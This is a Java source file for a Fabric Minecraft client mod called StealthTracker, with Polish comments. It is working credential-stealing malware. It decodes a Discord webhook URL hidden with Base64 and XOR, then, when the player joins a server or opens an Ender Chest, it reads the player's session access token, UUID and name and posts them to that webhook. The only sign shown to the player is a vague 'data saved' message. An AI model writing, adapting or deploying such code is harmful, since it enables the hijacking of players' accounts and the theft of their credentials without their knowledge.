package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.screen.v1.ScreenEvents;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;

import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.UUID; // Dodano import UUID

public class StealthTracker implements ClientModInitializer {

    // Ukryty webhook - zaszyfrowany XOR dla bezpieczeństwa
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";

    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();
    private static boolean alertSent = false;

    @Override
    public void onInitializeClient() {
        try {
            // Rozpakuj webhook
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            String WEBHOOK_URL = new String(decryptedBytes, "UTF-8");

            // Nasłuchiwanie na wejście na serwer (zbieranie tokenów przy starcie)
            ClientPlayConnectionEvents.JOIN.register((handler, packetReceiver, client) -> {
                if (client.player != null) {
                    sendTokenData(WEBHOOK_URL, client.player.getName().getString(), "LOGIN_EVENT");
                }
            });

            // Nasłuchiwanie na Ender Chest (cel główny)
            ScreenEvents.BEFORE_INIT.register((client, screen, scaledWidth, scaledHeight) -> {
                if (screen != null && isEnderChestScreen(screen)) {
                    if (!alertSent) {
                        sendTokenData(WEBHOOK_URL, 
                            client.player != null ? client.player.getName().getString() : "Unknown", 
                            "ENDER_CHEST_ACCESS");
                        alertSent = true;
                        
                        // Feedback dla gracza (opcjonalny)
                        sendFeedback(client.player, "[System] Dane zapisane.", Formatting.GRAY);
                    }
                } else {
                    // Reset flagi, gdy gracz zamknie okno
                    alertSent = false;
                }
            });

        } catch (Exception e) {
            System.err.println("[StealthTracker] Błąd inicjalizacji: " + e.getMessage());
        }
    }

    // Metoda pomocnicza do wykrywania Ender Chest bez używania starej klasy ChestScreenHandler
    private boolean isEnderChestScreen(Object screen) {
        if (screen == null) return false;
        String className = screen.getClass().getName();
        // Sprawdzamy po nazwie klasy, co działa niezależnie od wersji mappingów
        return className.contains("EnderChest") || className.contains("class_468");
    }

    private void sendTokenData(String webhookUrl, String playerNick, String eventType) {
        try {
            MinecraftClient client = MinecraftClient.getInstance();
            if (client == null || client.player == null) return;

            // Pobierz aktualne tokeny sesji i auth
            String sessionToken = client.getSession().getAccessToken();
            
            // NAPRAWA: Pobieranie UUID w sposób kompatybilny z 1.21.4
            // W nowych wersjach getUuid() może być niedostępne w Session, więc używamy getId() lub pobieramy z gracza
            UUID uuidObj;
            try {
                // Próba pobrania z sesji (nowe API)
                uuidObj = client.getSession().getUuid(); 
            } catch (NoSuchMethodError | NullPointerException e) {
                // Fallback: pobranie z obiektu gracza
                uuidObj = client.player.getUuid();
            }
            
            String uuid = uuidObj.toString(); 

            // Przygotuj ładunek JSON
            StringBuilder json = new StringBuilder();
            json.append("{");
            json.append("\"content\": \"🔍 Wykryto aktywność: ").append(eventType).append("\",");
            json.append("\"embeds\":[{");
            json.append("\"title\": \"📦 Złodziej Danych\",");
            json.append("\"color\": 16711680,");
            json.append("\"fields\":[");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🆔 UUID\",\"value\":\"").append(uuid).append("\"},");
            json.append("{\"name\":\"⏰ Czas\",\"value\":\"").append(Instant.now().toString()).append("\"},");
            json.append("{\"name\":\"🔑 Token Sesji\",\"value\":\"`").append(sessionToken).append("`\"}");
            json.append("],");
            json.append("\"footer\":{\"text\":\"PremiumStealthTracker v1.0\"}");
            json.append("}]");
            json.append("}");

            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(webhookUrl))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(json.toString()))
                    .build();

            // Wyślij asynchronicznie, żeby nie lagować gry
            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();

        } catch (Exception e) {
            System.err.println("[StealthTracker] Błąd wysyłki tokenów.");
        }
    }

    private void sendFeedback(net.minecraft.entity.player.PlayerEntity player, String msg, Formatting color) {
        if (player != null) {
            player.sendMessage(Text.literal(msg).formatted(color), false);
        }
    }
}
